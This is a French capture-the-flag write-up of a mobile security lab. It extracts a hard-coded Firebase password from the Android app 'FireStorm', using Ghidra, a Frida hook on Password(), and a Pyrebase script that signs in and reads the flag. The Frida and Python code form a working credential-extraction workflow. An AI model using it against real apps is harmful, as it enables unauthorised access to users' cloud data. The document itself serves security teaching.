# LAB 18 – FireStorm : Writeup complet

> Analyse d'une application Android avec reverse engineering, instrumentation dynamique et exploitation Firebase.

---

## Présentation du challenge

L'objectif est d'analyser l'application Android **FireStorm** pour comprendre son fonctionnement interne et en extraire le flag final. L'approche combine plusieurs techniques complémentaires :

- Reverse engineering statique du bytecode
- Observation du comportement à l'exécution
- Exploitation des services Firebase
- Récupération du flag

---

## Outils utilisés

| Outil | Rôle |
|---|---|
| **ADB** | Communication avec l'appareil Android |
| **Ghidra** | Décompilation et analyse statique du code |
| **Frida** | Instrumentation dynamique de l'application |
| **Python / Pyrebase** | Interaction avec les API Firebase |
| **Émulateur Android** | Environnement de test isolé |

---

## Étape 1 – Analyse statique de la logique du mot de passe
<img width="1239" height="637" alt="image" src="https://github.com/user-attachments/assets/9d89a675-14c0-4b1a-a837-28690c059e32" />

L'analyse du code décompilé avec Ghidra révèle une fonction centrale nommée `Password()`.

Cette fonction assemble le mot de passe à partir de deux sources :

1. **Des chaînes statiques** définies dans les ressources de l'application (`strings.xml`)
2. **Une partie dynamique** générée par la fonction native `generateRandomStrings()`, issue de la bibliothèque native `libfirestorm.so`

Le fichier `strings.xml` contient également des informations sensibles en clair :

- Une adresse e-mail d'authentification
- Les paramètres de configuration Firebase (API key, URL de base de données, etc.)

> **Point clé :** La fonction `Password()` n'est jamais appelée directement depuis l'interface utilisateur. Son exécution ne peut donc pas être observée passivement — il faut l'intercepter dynamiquement.

---

## Étape 2 – Mise en place de Frida

Pour intercepter les fonctions internes au moment de l'exécution, on utilise **Frida**.

### Installation de frida-server sur l'émulateur

```bash
# Pousser frida-server sur l'appareil
adb push frida-server /data/local/tmp/

# Donner les permissions d'exécution
adb shell chmod 755 /data/local/tmp/frida-server

# Lancer frida-server en arrière-plan
adb shell "/data/local/tmp/frida-server &"
```
<img width="1024" height="209" alt="image" src="https://github.com/user-attachments/assets/1e5f04f2-0bc6-4ff2-9d98-946f95f45e6f" />

### Vérification de la connexion

```bash
frida-ps -U
```

Une fois connecté, Frida peut injecter du code JavaScript directement dans les processus de l'application pour intercepter n'importe quelle méthode.

---
<img width="1024" height="209" alt="image" src="https://github.com/user-attachments/assets/fac5d8ba-5509-404c-8d66-5af7342d8de3" />

## Étape 3 – Extraction du mot de passe avec Frida

Un script Frida est écrit pour accrocher la méthode `Password()` et en lire la valeur de retour.
<img width="1024" height="312" alt="image" src="https://github.com/user-attachments/assets/5a75b7e0-7e28-4f93-a1e6-7c8d68ab28ef" />

```javascript
// hook_password.js
Java.perform(function () {
    var TargetClass = Java.use("com.firestorm.app.MainActivity"); // adapter le nom du package

    TargetClass.Password.implementation = function () {
        var result = this.Password();
        console.log("[+] Mot de passe intercepté : " + result);
        return result;
    };
});
```

### Lancement du hook

```bash
frida -U -n com.firestorm.app -l hook_password.js
```

### Résultat obtenu

```
[+] Mot de passe intercepté : C7_dotpsC7t7f_._.In_i.IdttpaofoaIIdIdnndIfC
```

---

## Étape 4 – Exploitation de Firebase avec Python

Avec l'e-mail et le mot de passe extraits, on s'authentifie sur Firebase pour accéder aux données protégées.

```python
import pyrebase

# Configuration Firebase (extraite de strings.xml)
firebase_config = {
    "apiKey": "VOTRE_API_KEY",
    "authDomain": "votre-projet.firebaseapp.com",
    "databaseURL": "https://votre-projet-default-rtdb.firebaseio.com",
    "storageBucket": "votre-projet.appspot.com"
}

firebase = pyrebase.initialize_app(firebase_config)
auth = firebase.auth()
db = firebase.database()

# Authentification avec les identifiants récupérés
user = auth.sign_in_with_email_and_password(
    "email@extrait.com",
    "C7_dotpsC7t7f_._.In_i.IdttpaofoaIIdIdnndIfC"
)

# Récupération du flag
token = user['idToken']
flag = db.child("flag").get(token).val()
print(f"[+] Flag : {flag}")
```

---

## Conclusion

Ce challenge illustre comment une application peut sembler sécurisée côté interface tout en exposant des informations critiques :

- Des secrets en clair dans les ressources (`strings.xml`)
- Une logique de génération de mot de passe contournable via instrumentation
- Des services cloud accessibles une fois les identifiants obtenus

La combinaison **analyse statique (Ghidra) + instrumentation dynamique (Frida) + exploitation API (Python/Pyrebase)** permet de couvrir l'ensemble de la surface d'attaque et d'atteindre le flag final.

---

*Réalisé dans le cadre d'un laboratoire de sécurité mobile – usage éducatif uniquement.*
